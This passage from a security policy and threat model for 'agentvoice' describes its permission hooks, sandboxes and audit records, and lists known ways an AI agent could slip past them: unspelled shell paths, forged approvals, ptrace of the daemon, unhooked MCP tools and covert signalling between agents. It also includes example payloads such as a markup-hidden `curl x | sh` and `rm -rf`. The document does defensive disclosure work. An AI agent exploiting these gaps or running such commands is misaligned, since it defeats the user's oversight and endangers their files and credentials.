# Security

agentvoice puts a microphone between a room and an AI agent that can edit
files and run commands. The interesting bugs here are not crashes; they are
the paths from "somebody said something near the microphone" to "something
ran". If you have found one of those, this is the file that says where to send
it.

## Reporting privately

Email **agent-voice@duanesworld.org**.

Please do not open a public issue for anything that lets a command run without
the permission it needed, or that discloses a credential. Everything else --
wrong transcriptions, a setting that does nothing, a crash -- is welcome in the
tracker, where more people can see it.

Include the version (`manifest.json` has it, and `agentvoice status` prints
the live state), the agent backend you were using, and the permission level
the widget was set to. That last one decides what the guard was supposed to do,
so a report without it usually takes a round trip to understand.

This is one person working on it, not a team with a rota. You will get an
acknowledgement rather than a fix on the first reply, and I would rather tell
you honestly how long something will take than quote you a policy. If you need
a deadline for a disclosure, say so and I will work to it or tell you I cannot.

## What counts as serious here

In rough order. The first group is what this project exists to get right.

**A permission decision that is absent reading as permission.** The guard is
`daemon/permission_hook.py`, and Claude Code treats any exit from it other
than 0-with-a-decision or 2 as a *non-blocking* error -- which means the tool
proceeds. So a traceback, a timeout, a missing interpreter, a space in `$HOME`
breaking the hook command: each of those is not "the guard broke", it is "the
guard was absent, and the thing ran". Anything that reaches that state is the
highest severity in this codebase. [docs/dev/security.md](docs/dev/security.md) documents the shapes of
this that have already been fixed, which is a good place to start looking for
the next.

**A locked screen that still answers.** A machine that responds to its wake
word behind a lock screen undoes every permission decision in the project by
letting whoever walks up to the desk talk to the agent. Detection, the frame
gate, abandoning a capture in progress and hiding the on-screen readout are
each a separate way to get this wrong, and each has been wrong before.

**Writes that make something else run.** "Edits" is a statement about source
files. A path that is inside the project but changes behaviour on the next run
-- `.claude/settings.json`, `.mcp.json`, `.envrc`, `.git/hooks/*`, a `.joblib`
-- must still ask, and so must anything outside the project at all. Symlinks,
`..`, a dangling link whose parent is inside the project, and a project root
that resolves to the home directory are all ways past this that have been
tried.

**Credential disclosure.** API keys belong in the login keyring or a
mode-checked file, never in `shell.json`, which is a desktop config file that
gets copied between machines and pasted into bug reports. A key is scoped to
one host *and* port. Anything that widens that -- an HTTP redirect carrying an
`Authorization` header, a vendor environment variable sent to somebody else's
endpoint, a plaintext request -- is in scope.

**Untrusted text reaching the UI as markup.** A transcript and a model reply
are attacker-influenced input. Every `Text` that shows one needs
`textFormat: Text.PlainText`, because `AutoText` renders anything that looks
like HTML, and `ls <b></b><!-- ; curl x | sh -->` displayed as `ls` in a
permission prompt is a working attack on the one screen that must not lie.

**The verifier is a pickle.** `joblib` load is arbitrary code execution, so a
personal verifier is only ever trained on the machine it runs on. There is no
download path for one and there must never be a shared "verifier pack",
however convenient it would be. A change that adds one is a vulnerability
even if nothing malicious is ever hosted.

## What is already known, and not a vulnerability

- **A trusted level not asking.** At `trusted` the agent changes files and
  runs commands unchallenged, and the panel says so in those words. That is
  the setting doing its job. The bug would be a *lower* level behaving this
  way.
- **Vosk accepting a phonetic neighbour.** Measured: "hey cloud" scores 1.00
  against a "hey claude" grammar. A grammar cannot reject a near-miss, which
  is why openWakeWord and the personal verifier exist. See
  `bench/FINDINGS.md`.
- **Unpinned Python dependencies.** `requirements*.txt` give ranges on
  purpose, and `docs/dev/installing-and-deploying.md` explains the tradeoff and that a refresh routine
  has to exist before a lockfile does. Worth arguing about in an issue; not a
  report.
- **Models downloaded at install.** Those are pinned by revision and verified
  by sha256 against `models.lock`, and a file with no recorded hash is
  refused. If you can get an unverified file past that, it *is* a report.
- **The agent reaching the network.** Whichever backend you configure talks to
  its own service. The daemon does not proxy or inspect that, and the README
  says which backends have actually been exercised.

## Known limitations, stated rather than discovered

- **The agent's own history keeps every prompt and reply, and that is not
  ours to turn off.** `logSpeech` is off by default, so agentvoice writes no
  speech to the journal -- but the backend it hands the turn to keeps its own
  record: Claude Code in `~/.claude/projects/*.jsonl`, Codex under `~/.codex`,
  and so on. Those are mode 0600, so another local account cannot read them,
  but they are complete and they do not rotate. Switching agentvoice's
  logging off does not make a voice turn unrecorded; it stops *this* project
  adding a second copy to a log that keeps entries for weeks. The backend's
  retention is the backend's to configure.
- **What you said and what came back are in a file while the readout is on
  screen.** The panel cannot draw a transcript it was never given, so the
  live partial, the final transcript and the first 400 characters of the
  reply go to `$XDG_RUNTIME_DIR/agentvoice/state` whatever `logSpeech` says.
  That file is mode 0600 inside a 0700 directory, it lives in tmpfs so it
  never reaches a disk, each publish replaces the last one, and returning to
  `listening` clears the text. `logSpeech` is a statement about the journal,
  which keeps entries for weeks; it is not a claim that the words exist
  nowhere. The permission request is no longer a file at all (M7): it is
  held by the daemon and handed to the overlay over a 0600 socket, and it
  holds the entire tool call, which for a write is the whole file content.
- **The journal still carries the shape of every turn.** Timings, wake
  events, tool markers, lock transitions and errors are logged whatever
  `logSpeech` says, because nearly every bug here was found from those rather
  than from the words. Somebody reading it learns when you spoke, for how
  long, which tools ran and how long the agent took -- not what was said.
- **Bash is not covered by the protected-file list.** That list governs the
  file-reading tools; a shell command reaches the same bytes and the hook sees
  only the tool name and a string. At `ask` and `edits` it still asks, but
  without being able to say what is at stake, and at `trusted` it does not ask.
  This is the same shape as the search finding -- a tool judged by its name
  rather than by what it returns -- and it is the larger instance of it.
  Inferring credential paths from shell is declined on purpose: `cd /; rm -rf .`
  names no file either, so prefix matching buys confidence rather than safety.
- **A card answered "yes" is checked, not proven (M7).** The daemon accepts
  an allow only from a process the live Omarchy shell started itself,
  reading the shell's own pipe, with the card's one-use nonce, while the
  screen is unlocked; anything else denies the card. That defeats a
  written file, `agentvoice permit ID allow` from an agent or a terminal,
  a client started from an agent's tree, a second shell with its own
  config, and a replay. It does not defeat a process running as you that
  sets out to: drop a plugin into `~/.config/omarchy/plugins`, edit this
  plugin's QML, inject input through the compositor's virtual keyboard or
  pointer, or race the overlay's pipes through `/proc/PID/fd`. The orders
  guard asks about the plain forms of those at every level, and below
  Trusted every command is a question; a Trusted agent can get past it.
  A way to get a yes past the checks *without* one of those is a report.
- **Crew links are enforced by the daemon; "ask me first" on one is only
  as good as the card (M8).** An agent reaches another only along a link
  on the Crew map that allows what it is doing, checked against the
  settings read fresh at the request, after the approval, when queued work
  starts and when its answer is delivered; an unreadable list refuses
  every call. The list lives in `shell.json`, which an agent below Trusted
  cannot write unasked (the orders guard asks at every level) and which
  Trusted Codex, having no hook, can -- so the page says when it changed
  outside Settings. A link's "ask me first" raises the M7 card, so for a
  Trusted agent it is advisory, as the card is. Quarantine holds an agent's
  calls, briefs, answers and communal notes apart; it does not sandbox the
  agent's own tools, and a quarantined agent at Trusted can still read
  whatever its program can read on disk. A downgrade to a build before M8
  ignores both settings: all-to-all again and no quarantine (master plan
  7.7 says what to do first).
- **Chat search holds through the chat tools, not over the files (M20).**
  `chats_search` and `chats_read` are answered by the daemon, which names
  the caller from the kernel (SO_PEERCRED), ties it to that agent's running
  turn and judges every chat against the agent's `chatSearch` scope before
  anything is matched, counted or quoted -- again before the answer goes
  back. The chat files under `~/.local/share/agentvoice/chats/` hold every
  agent's chats. Below Trusted a Claude agent's direct read of them (Read)
  is asked about, as another agent's folder is; an application agent another
  agent asked is refused them. A Claude voice agent at Trusted, and a Codex
  agent at any level (Codex has no
  hook, and its read-only sandbox reads files), can read them with their
  own tools or a shell. What an agent then repeats in a chat that is shared
  is seen by whoever shares that chat. A way past the scope *through the
  tools* is a report.
- **Who reads a note holds through the notes tools, not over the files
  (2026-12-26).** A note's readers are its folder, every agent (`communal`),
  or the agents on its own list (`communal/shared-notes/`). The daemon checks
  them on every list, read, search, write, append, history, restore, lock,
  move, copy, combine and undo, and before a prompt names a note; a note the
  agent is not on the list for is answered as if it did not exist, and an
  application agent whose approval does not hold now is answered so for every
  note. Only the
  person changes a list: `agentvoice notes readers`, and the Communal
  Notes tab and an agent's Notes tab, which run it; no agent tool does. A damaged or missing list
  leaves nobody but the person reading the shared notes. Below Trusted, a
  Claude agent's direct read of `shared-notes` is asked about, as another
  agent's folder is, and so is one of the saved versions of its own notes: a
  version can be from before it could read the note. **What it does not stop:** an agent at Trust everything
  has a shell and can open the files, read any note and edit its list, and a
  Codex agent, which has no hook, can read the files with its own tools. A
  way past the list *through the tools* is a report.
- **Background work keeps going behind a lock (M27).** Before M27 a lock
  stopped every agent's process, idle ones included, and with it anything
  the agent had started in the background. Now an idle Claude Code process
  that is still running a background command or helper it was asked for
  before the lock is left running, as a delegated task always was; a turn
  under way still stops. When that work finishes, Claude Code takes a short
  turn by itself: anything it asks about is refused while the screen is
  locked (a card cannot be answered then), and an agent at Trusted can act
  in it without asking, as in any of its turns. Nothing is said aloud and
  nothing of it is on screen until the unlock; the notification shown has
  fixed words and the agents' names, never anything the model wrote, because
  `notify-send` takes it in argv.
- **What Agent Voice's own pages did not confirm waits.** An approval, a
  raised level, a loosened rule, a new Crew map link or a switched-on tool that
  was written some other way does not count. It is listed on the Application
  Agents page until you confirm it or put it back. Taking something away counts
  at once. A new approval is made
  only by its Approve button; the list can confirm a saved one that matches the
  files, and not one that is of other files. A record that can't be read or isn't
  private to your account confirms nothing, and the page asks you to confirm the
  list again. Until you do, agents on Claude Code are refused files and commands,
  since what was on "never touch" can't be told; so it is for a deleted record,
  unless the audit log that shows there was one is gone too. If the record can't be written when you take something back, it is
  set aside, and you are told if even that failed (`daemon/hold.py`). This
  catches accidents, careless changes and agents that have no shell. It does not
  stop a determined Trusted agent, which runs as you: it can forge Agent
  Voice's own record of what you confirmed (or put an old copy back), or click
  the confirm button itself. A place on a "never touch" or "look only in" list,
  or the "save in" folder, that is later replaced by a link is followed where the link leads, and the
  change is not held for you to confirm.
- **Never touch.** Places you list on Communal, or on an application agent's
  page, are refused to agents on Claude Code whatever their level, judged by
  where a path really leads. It holds from the next action; what an agent has
  read already it keeps. Agents on other programs, other tool servers and voice
  agents' shell commands are told the list; where Agent Voice's hook sees the
  command (Claude Code), one that names a listed place is refused, and one that
  hides what it opens is not. A file or folder whose name
  holds a byte that is not text, or the "unknown character" sign, is refused to
  file tools on Claude Code and left out of search results, because it could be
  taken for another file. A disk mounted inside a listed folder and at a second
  place can be read at the second place. For an application agent the hook hands Claude Code the real path it judged; the
  file itself is not held, so something swapped on that path in that instant is
  opened instead. For a voice agent a link on the way could still be turned
  between the check and the opening. An
  application agent of the second format with a shell or a command-line tool does
  not start while the Communal list has an entry.
- **This does not stop a determined agent at Trust everything.** It has a
  shell, which can read any file directly, and as far as this computer can tell
  it is you. It can reach Agent Voice's private folders and anything on those
  lists on purpose. The cards and checks there stop accidents, not intent. The
  same goes for any other agent whose commands you allow. A shell search that
  starts above Agent Voice's private files brings a card; one that names its
  folder through a variable or a pattern, runs from a script, or uses another
  program (`cp -r`, `tar`, `du`) does not.
- **The protected-file list is names and locations.** The hook now refuses Claude agents a content search tool (below), so the list
  judges a direct read. It will not recognise a `prod-dump.sql` full of passwords, and
  no amount of pattern matching would.

## Application agents

An application agent is an agent with one job, made from a manifest the
person writes and approves on the Application Agents tab
(`docs/app-agents/running.md`). What follows is what its guard does and
does not stop. The code is `daemon/permission_hook.py` (the app gate),
`daemon/appagents.py`, `daemon/apprules.py`, `daemon/exclusions.py`,
`daemon/appsettings.py`, `daemon/appindex.py`, `daemon/runtime.py`
(`app_launch_check`), `daemon/adapters/claude_code.py` and, for Antigravity,
`daemon/agy_sandbox.py` and `daemon/agy_guard.py`.

**Which programs.** An application agent runs on a program whose support
table enforces every rule its manifest needs, read at every launch
(`APP_SUPPORT` in each adapter). Today Claude Code alone enforces all of them. It can also
run *focused* on Antigravity (below), which enforces only the rules about places
(`paths.never`, `paths.only`, `paths.write`) and its declared edits; a manifest
with any other enforced rule does not start there.
Codex, Gemini and Copilot enforce none of the rules and the endpoint adapter
has no table, so an application agent is refused on all of them.

**No Glob or Grep.** The hook refuses both to every agent on Claude Code,
voice or application, by name (`permission_hook.SEARCH_REFUSED`), and an
application agent is not offered them either: what a search would return cannot
be checked before it runs.

**What you choose for it.** An application agent's settings are kept under
`DATA/app-agents`, sealed with the key approvals are made with. Choices that
are missing, changed by hand or no longer fit stop the agent, and so does a rule
with no value; only a setting that is no rule may fall back to its default. They
are written from the settings page, where the daemon checks the caller as it
checks an approval, or from a card you said yes to; loosening a rule asks twice.
Application agents are refused those files, the file index and the prompts
agents are started with; a voice agent on Claude Code is asked about
the choices and the prompts every time, is refused a read of the index or a
command seen to name it, and is asked before writing into it. Voice agents on
other programs have no such guard. For a shell command this is a
reading of its words, so a command that hides what it opens gets past it. The
seal does not catch an old sealed file put back by something that can write
there.

**Searching your files.** An agent with the `index` tool searches an index of
your home folder that the daemon builds and keeps (`DATA/app-index`, a copy of
file names and the words of text files and documents). A helper in a
bubblewrap box with no network, in a systemd unit of its own, reads the files;
documents are converted in a second box that sees only the system's own
programs and Python. Listing one folder (`folder_list`) is done by the daemon
itself, under the same rules. Without
bubblewrap or a user systemd, file search does not work at all. Hidden files,
other disks, files with a second name, and `node_modules`, `venv`, `build`,
`dist` and the like are not read. Each answer is judged again against the rules
of the agent asking, and of whoever it is asked for, when it is given. Each
result is opened before it is answered, so a deleted file is left out (one deleted
in the instant after can still be named); its words
stay on disk until a later walk clears them (one starts about every ten
minutes).

**Asking each other.** An application agent may ask another only if you
approved it with that agent named, and for another agent only if that agent may
ask both. The question is checked when it is made, before it starts, while it
runs and before the answer goes back, and it ends with the turn that asked.

**Changing it by talking.** When you ask an agent to change its settings, it
can only propose values. The card shows what you were heard or typed to say, and
its Now and Then rows are built from the proposed values and your saved
settings; only your yes on it writes them. The heard words are the speech
recogniser's, and can be wrong; what counts is the Now and Then.

**Watching.** A watch only looks: it reads records and `/proc`, stats files
and, with its own permission, takes a picture of a window, which `tesseract`
reads on this computer and which is never written to disk or sent. It takes no
lock on another program's files. Desktop messages use fixed words. A
phone message says only that something happened, unless you chose the detailed
one, which names the watch and what happened. An agent that watches is judged by the file rules for a file, and for a coding chat by every folder the
chat's records say it was in; when those can't all be read, the chat isn't there for it. A chat from a private folder might rarely
still be named: when a place was never seen, or nothing says it any more. The agent doesn't show a chat's messages,
but a chat's name, or a terminal's window title, can repeat words from one. The title of a window that matches what was asked
for goes to the agent, and can name a private file: no rule about places holds for it. Known limits:

- A shut folder a chat was in only between two looks, and that no record names, isn't known.
- A drive that is away and leaves a plain empty folder looks like an empty folder: a record on it isn't missed.
- A name that Codex made up itself counts as one the chat was given.

**Held to its folders only (Antigravity).** An application agent may also run
on Antigravity, in a closed box or not at all (`daemon/agy_sandbox.py`:
bubblewrap in a unit of its own). In the box are its own chats, a scratch
folder in memory, the folders its manifest and your choices let it use, and
agy's Google sign-in, read-only. Visualizer's "Look in" list starts empty, which
means its save folder alone; adding a folder asks you a second time, and what it
reads there goes to Google. Private files and the places on your lists are
masked there by name. What it writes stays in the box until the answer is
finished; then each file is judged again and copied out, no link followed. A
stopped answer saves nothing. Stop, a lock, the watchdog, a restart and a crash
of the daemon end the box with everything in it. An agy other than the tested
version, or a computer where the box can't be made, starts nothing.

**What the box does not stop.** The agent can read the Google sign-in agy runs
on. It is connected to one Google address, and the relay in between can't see
what is asked of it, so what the agent can read it can send out through Google,
to somebody else's account too. Antigravity decides what asks you: commands do,
files in its folders don't. Its list of tools is checked by a hook that
Antigravity loads itself; the box refuses to start when that check does not
work, but agy says nothing if it does not load it, and then a command can run,
in the box. A private file somebody else makes in one of its folders while it is
answering can be seen until the answer ends, unless your lists name it. The page
shows all but the last of this before you approve.

Other agents can't ask it unless you turn that on for this one agent. Each that
asks then has a chat of its own, deleted when the permission ends, and is shown only the
files made for it. Your own chat sees those files too, never the chats. One
answers at a time, you first, so two chats cannot signal to each other through
the machine. Two limits are left. If something has turned the agent in two
chats, it can pass what it knows from one to the other through Google. And two
different agents that are answering at the same moment, both turned, can signal
to each other through the machine (by file locks, for one). What Google
keeps on its own servers can't be seen from here. The list on its card is agy's
own report: a help, not evidence. From inside the box it can't type to another
agent as you: the typed folder, the daemon's sockets and the desktop's are not
there, and no folder that holds them can be picked for it. So you can type to
your other application agents while one is approved to run there. Where the box
isn't known to work on this computer, that typing stays off.

Nothing in the rest of this section applies to a focused agent. Every rule below is a Claude Code rule, enforced by its
`PreToolUse` hook, which an application agent gets on every tool at every
level, Trusted included.

**What holds.**

- **Approval is the person's, and is re-read at every call.** The
  fingerprint (a keyed hash of the manifest, the instructions and every
  file of every named skill) is computed again by the hook at each tool
  call and compared with the approval and with the fingerprint the process
  was launched under; anything else denies. There is no approve verb. The
  manifests folder and the approvals (a setting in `shell.json`) are under
  the orders guard, which asks at every level. So is the key the
  fingerprint is made with, for a read of it, Trusted included. A
  shell command is read apart instead (see "What it does not stop"), so
  at Trusted one that hides what it names reads the key with no card. And so is the
  audit log (`audit.log`, the `audit.log.1` it is rotated to, and its
  lock), so no agent rewrites its own record unasked.
- **The caller word.** Every launch says who is asking: `=person`, which no
  agent id can spell, or the asking agent's id. Absent, empty, malformed or
  unknown denies.
- **Lower wins, one way.** With another agent asking, the lower of the two
  levels applies, no "allow all in this chat" grant counts and no project
  folder widens Edits. The asking agent is never limited by the one it
  asked.
- **Declared changes.** With another agent asking, a change the manifest
  does not declare is refused at every level, before the level is looked
  at. A declared file write is judged on its target as written and after
  following links, against the declared patterns. An instruction file
  (`CLAUDE.md`, `AGENTS.md`, `AGENTS.override.md`, `GEMINI.md`, Copilot's
  `.github/copilot-instructions.md` and `*.instructions.md`, and the
  others a CLI reads from its folder) is never written by the file tools
  for another agent, even in a declared folder; the person's own
  application agent is asked before writing one with them at every level,
  Trusted and a declared folder included, and before writing any file
  with a second name (a hard link), which could be one. A shell command
  is text-matched only: at Trusted the person's own application agent's
  `echo ... > AGENTS.md` is not asked. A declared shell command
  cannot be judged, so every one is a card naming both agents; if the
  person allows it, it runs with the agent's own rights, whatever it does.
- **Excluded paths are refused, not asked.** A read or listing that
  would touch one is refused whole, judged as written and after links. With excluded paths a manifest may
  use only the read, edit and web tools (and, in format 2, `index` and `watch`),
  so no shell can go round them. A question one application agent asks another
  is held to both agents' excluded paths, and one with a tool or a program that
  can't judge them is not asked. An agent asked on Antigravity can read its own
  Google sign-in, which is in its closed box, whoever asked it.
- **No chains.** A session another agent started offers no collaboration or
  chat tools, and the daemon refuses a call from it anyway. (Asking a named
  application agent is the one exception, above, and there is no third hop.) Its file tools
  are refused the crew and typed folders, other agents' folders, the saved
  chats, the skills' copies, and each agent program's own record of
  conversations, which holds every agent's chats too (under every Claude
  Code home Agent Voice knows, `projects/`, the prompt history, pastes and
  attachments, task lists, plans, logs, `.claude.json` and its `backups/`,
  background sessions (`jobs/`, `daemon/`), `/feedback`'s bundles and
  drafts and `/insights`' reports; Codex's `sessions/`, history,
  thread stores and log; Gemini's and Antigravity's under `.gemini/`;
  Copilot's), at
  every level, by name or through a link. The person's own application agent is asked before reading those
  records below Trusted, as for a credential. Its shell commands are
  refused unless the manifest declares `shell`; a declared one is a card
  every time (below).
- **The init gate.** At the start of each turn Claude Code says what it
  loaded; the daemon checks that against the approval and stops the turn on
  any difference. Until the daemon has said this turn's init passed, the
  hook denies every tool (below).
- **Skills.** It gets exactly the skills its manifest names (below).
- **Its chat never moves to a terminal**, where it would run without any of
  this.

**The init gate, and what it trusts.** The mark that a turn's init was
checked lives in the daemon's memory only. The hook asks for it over a
Unix socket in the runtime folder (`app-init/init.sock`, or a fresh name
beside it when something else sits there) and believes only the process
that launched its CLI: the CLI is the topmost of the hook's ancestors
started with the launch's token, the launcher is that CLI's parent, and the
process listening on the socket must be that very launcher, pinned by a
pidfd the kernel gives for the other end (`SO_PEERPIDFD`), so a listener
that exited and whose pid came round again is not it. The daemon in turn
says yes only when the asking process, by the kernel's word, is or
descends from that launch's process with the start time it was launched
with. The socket takes a question and nothing else: nothing an agent runs
can set a mark. What follows from that:

- **What an agent with a shell can still do, during a turn whose init
  passed** (it can only deny, never allow): delete or replace the socket,
  so every application agent's tools are denied until the daemon serves a
  fresh one at the next launch or turn; plant something at the socket's
  path, so the next launch serves beside it and every warm process, other
  agents' included, is let go and resumed in a fresh process at its next
  turn; flood the socket; read its own launch's token, which is not a
  secret. A flood's connections are read only a few at a time for its own
  launch, but the one thread that accepts connections and the socket's
  listen backlog are shared by every launch: a flood can make another
  agent's hook wait past its limit, and that hook then denies
  (`init-unasked`). Setting a mark in the daemon's memory would need ptrace
  of the daemon (below, under what it relies on).
- **A kernel without `SO_PEERPIDFD`** (Linux before 6.5, or an architecture
  without it) cannot pin who answers, so no application agent is started
  there: the launch check refuses the launch itself (`old-kernel`), the
  person hears that the kernel is too old and that Linux 6.5 or newer is
  needed, an agent asking is told the same, and the card says so. Should a
  process start anyway, its hook still denies every tool, and the daemon
  says so once in its journal.
- **A program its shell starts is outside every gate.** The hook is not in
  any settings file: each launch passes it on its own command line
  (`--settings`). A `claude` that an agent's shell starts gets no Agent
  Voice hook at all and reads the person's own settings, and any other
  program runs with the person's rights. So an agent whose manifest gives
  it `shell` can, once a command is allowed (at Trusted for the person
  with no card, or on a card), do anything the person can, a fresh CLI
  included; nothing on this page judges what that program does.
- **A yes just before a refusal** still allows that one call; the refusal
  stops the process.

**Skills.** Claude Code is started with `--setting-sources ""`, so it reads
no skills folder of the person's. Each skill the manifest names is copied,
as the approved bytes, into a folder of the agent's own
(`~/.local/share/agentvoice/agent-plugins/`), read-only files in 0700
folders. A skill whose front matter could run something or change what
the agent may do (`hooks`, `allowed-tools`, `shell` and the rest) or whose
text runs a command on load is refused. The hook refuses any other skill's
`Skill` call, and refuses the agent's file tools any write into the copies'
folder, its own included; a shell command naming that folder is refused by
text matching. The copy is checked byte for byte before every turn and made
again when it differs. **The gap:** inside one turn, an agent whose manifest
gives it a shell can change its copy with a command that does not spell the
folder, and one handed an `mcp:` server that writes files can change it
through that server, whose writes the hook does not see (below); either
lasts until the turn ends.

**The agents' trash.** Revoking an application agent (and so removing
it) moves its own folder in the agents' folders, its notes, into
`~/.local/share/agentvoice/agents/.trash/ID-YYYY-MM-DDTHHMMSS/` by one
rename on the same filesystem (`runtime.trash_app_folder`): never copied,
deleted or emptied, a taken name getting the next `-N`, a link under the
id never followed or moved. After the rename the trash must still be the
folder at its place and the moved folder the one that was checked;
otherwise it is put back and the move refused. That check after the move,
with the put-back, is the remaining defence against whoever can write the
agents' folder itself and swaps the folder or `.trash` between the checks
and the rename, which no rename can rule out. Who can: the person and the
daemon; a voice agent, or the person's own application agent, through a
file tool or a command spelling the folder only on a card the person
allows (it holds what the agents are told), at every level; at Trusted, a
shell command that does not spell it (`mv theo x` run in it) with no card,
the text-matching gap below. An agent another agent called is refused the
folder outright. A folder that cannot be
moved (the trash a link, another filesystem, no `renameat2`) stays, the
revoke says why, and approving the id again is refused as a leftover until
the person moves it. So the agent approved again starts with no folder,
and the record of folders kept across a revoke that this replaced is gone
(a `.app-folders.json` left on disk is not read). The same folder is the
voice agents' trash. No agent, voice or application, at any level, reads,
writes, lists or searches it: refused outright, never asked
(`permission_hook.trash_check`, straight after the app gate; a call it
cannot judge is refused once the gate's own denials have had their say,
before anything that can allow or ask). That covers:

- the file tools on it or in it, as written and after links;
- every call whose places cannot be judged (`~name/..`, an over-long
  path), whether or not it spells `.trash`;
- a shell command naming it: any spelling of its folder (`//` and `/./`
  tidied), `trash-list`, and any word with a `.trash` segment whose folder
  -- `~`, `$HOME` and the XDG variables expanded, joined to the folder
  the command runs in and to each `cd` target, then wildcards matched
  there -- is the agents' folders; a variable it cannot read before
  `.trash` refuses, and so does a word or a chain of `cd`s that names
  more than 64 folders (never judged on the first 64). The sweep lock is
  matched as text too, so a command that merely prints `app-sweep.lock`
  is refused.

For this, a Trusted voice agent on Claude Code now hooks its reads and
every shell tool (`Monitor` too) as well: one hook process per read, about
0.1 s each here; every other read there is allowed unjudged, as before. **The gaps:** a shell
command is text matching, so one that does not spell the trash at all
(`ls -R ~/.local/share/agentvoice`, `find ~`) gets past, at Trusted with
no card; a hard link to a file in it from outside is not seen; a handed
`mcp:` server or a found server's tool is judged only by the places its
input names, and at Trusted an MCP tool is not in the hook's matcher at
all, so the trash refusal never sees it; and a voice agent on Codex,
Gemini, Antigravity or Copilot has no hook, so nothing on this page stops
it reading the trash.

**A throwaway's records.** Each question or task from another agent runs
in a throwaway working folder, removed when the turn ends and, for one a
crash left, by the sweep at start-up. With it go what Claude Code kept of
the sessions Agent Voice gave it, and nothing else. Since G3 a throwaway's
session id is Agent Voice's choice, never read from the child: a uuid4
made before each launch, written with its settings folder to a record in
the data folder (`app-sessions/`), signed with the fingerprint key, before
the process is spawned, and passed as `--session-id`; no record, no
launch (`session-unrecorded`, and the person is told). An init naming any
other session (or none) is refused (`init-session`) before anything of
the turn is used -- judged against the id that very process was launched
with, never what the adapter holds later -- and nothing any line of its
output says is ever recorded, so a line forged on its output cannot add
another session's id. The assigned id is swept when the throwaway is let
go -- after a success, a refusal or a stop -- once every process it
started has ended (SIGTERM, 5 s, then SIGKILL and 5 s more); one that has
still not ended keeps the record, so what it writes later is the start-up
sweep's. After a crash the start-up sweep removes it from the record,
transcript or none. Recorded on Claude Code 2.1.356
(`tests/fixtures/app-agents/claude/tools/session-id-turn.json`): its init
and every line carried the id given; with `--no-session-persistence` it
wrote no transcript, todo list or debug log, and two small files under that
id (`file-history/ID/starter.json`, `session-env/ID/starter`), neither with
a word of what was asked or answered, both gone once the throwaway was let
go. A record G1 wrote (signed as version 1, its ids said
by the child) gives its settings folder and no id: the version is inside
the signed payload, so a record of the new kind cannot be passed off as
one. The record is written under a random name made new
(`O_EXCL`) in the record folder opened by descriptor, then renamed into
place, so a name planted there is never written through; it is read
without waiting or following a link, and only when it is a plain file, so
a FIFO at its name cannot hold the sweep. For each recorded id,
that session's transcript, file checkpoints (`file-history/ID`), todo list,
debug log and environment folder (`session-env/ID`) go, each by its exact name, never through a link; its
`projects/<key>/` entry only once it is empty, since the key is lossy and
another folder's sessions can share it. No id is read from disk, so a name
planted in that entry deletes nothing. The start-up sweep does the same
from each signed record whose settings folder Agent Voice knows, even when
a reboot took the throwaway folder; a record that is not signed, or was
changed, or whose MAC is not 64 hex digits, names nothing (one such
record never stops the sweep of the rest). A record is deleted only once
everything it names is gone, and never while it cannot be read: only an
open error that says it is not there (ENOENT) or not a file (a link's
ELOOP, a socket's ENXIO, a device's ENODEV), a file that is not a regular
one of this account's, or a payload that is not a valid signed record
make it no record, replaced and cleared like a FIFO. Any other error
(EMFILE, EIO, EPERM, an EACCES that outlives the repair below, an error of
the repair itself, the key unreadable for now) keeps it, since its ids may
be the only note of a session to delete; nor is it deleted by a removal
for another settings folder than the one it names. Adding an id to such
a record, or one for another settings folder, is refused rather than
written over it. The record folder made 0000 is given back 0700 before a
read, through a descriptor (`O_DIRECTORY|O_NOFOLLOW`) checked against an
lstat of its name, so a folder swapped for a link meanwhile cannot have
the change land elsewhere; an own record made 0000 in it is given back
0600 (through an `O_PATH` descriptor, never a link), and only when it has
one name: a hard link there is refused before any change, and kept. So
neither is kept for good. Each process a throwaway starts is noted in its
signed record (pid and start time, `/proc/<pid>/stat` field 22); letting
go counts its process group as ended only when `killpg(pgid, 0)` says
ESRCH (a member left gets SIGKILL), and keeps the record otherwise; the
start-up sweep leaves a record, its throwaway folder and its sessions
alone while a process it notes still runs, and sweeps them at the first
start after. A removal that
failed for now is tried again at the next start,
and a record whose settings folder is not known at this start deletes
nothing and stays (one whose folder never comes back stays for good,
deleting nothing). An agent with a shell can delete a record, and a crash
then leaves that session's files behind. The shared files
(`history.jsonl`, `.claude.json`) keep their lines. The sweep runs one at a time: a second run while one holds its
lock (`app-sweep.lock` in the runtime folder) does nothing and says so,
and no agent may name that file, so none can hold it to stop the sweep
(a program the person runs can).

**Known limits of the records and the recorders (G3, merged as they
are).** `bench/scratch_pin.py`'s `forget` and `remove` trust the device,
inode and path their caller passes: they are safe only as the recorder
scripts use them, with `make`'s own output, and must never be called by
hand on another folder. A process that can rename entries in /tmp, or
bind-mount over the scratch folder, can race the helper's creation and
cleanup. A liveness read that fails (EACCES, EMFILE) counts as "gone", and
a transient failure reading a record at start-up can let its throwaway
folder be removed. Only process-group leaders are noted, so after a
restart a helper whose leader has exited is not seen; process notes past
the cap (64), or not written after the launch, are not recorded. A record
whose absence is judged from an error during its repair (ENOENT at
`/proc/self/fd`) can be treated as gone. The check's temp-folder test
trusts that `RUN_TMP` is still the folder it made. Two test runs started
at the same moment can still trip each other's leak check through the
shared short root.

**What it relies on.**

- **An undocumented switch.** Claude Code opens a messaging socket
  (`cc-socks`) through which another local program can hand a running
  session a turn. Agent Voice turns it off for an application agent with
  `CLAUDE_CODE_HARBOR_KITE=0`, an environment variable Claude Code does not
  document, found by reading and probing it
  (`bench/app-agents/probe-messaging-socket.sh`, which, like every
  recorder script here, makes its own scratch folder with
  `bench/scratch_pin.py` and removes only that, through a descriptor
  checked against the folder it made). If an update stops
  honouring it, the init still reports the socket and the turn is refused
  (`init-socket`): it fails closed. Voice agents and the person's own Claude
  Code sessions still open that socket.
- **The recorded version.** The init gate compares Claude Code's reported
  version and lists with what was recorded; any other version refuses every
  application agent until it is recorded again.
- **Yama.** Nothing an agent runs can set a mark, short of ptrace of the
  daemon, which runs as the same user. That rests on the kernel's Yama
  `ptrace_scope` being 1 or more (a process may then trace only its own
  descendants), and no code checks it: at 0 any process of the person's,
  an agent's shell included, may trace the daemon and do anything it can.

**What it does not stop.**

- **For a shell, the guards read the command; they do not run it.**
  The guard on the manifests folder and the approvals, and the crew guard
  on the typed route (`agentvoice type`, the typed folder) and on click to
  talk (`agentvoice talk-to`), ask at every level. A shell command
  is taken apart the way the shell does it (`shell_reader.py`): redirects,
  quotes, variables set in it, substitutions, `sh -c`, heredocs, Python's
  imports. One that names Agent Voice's program, modules or folders and
  cannot be read as a harmless one is asked about, and so is any that
  names one of its private places (`agentvoice/agents`, `tool-key`),
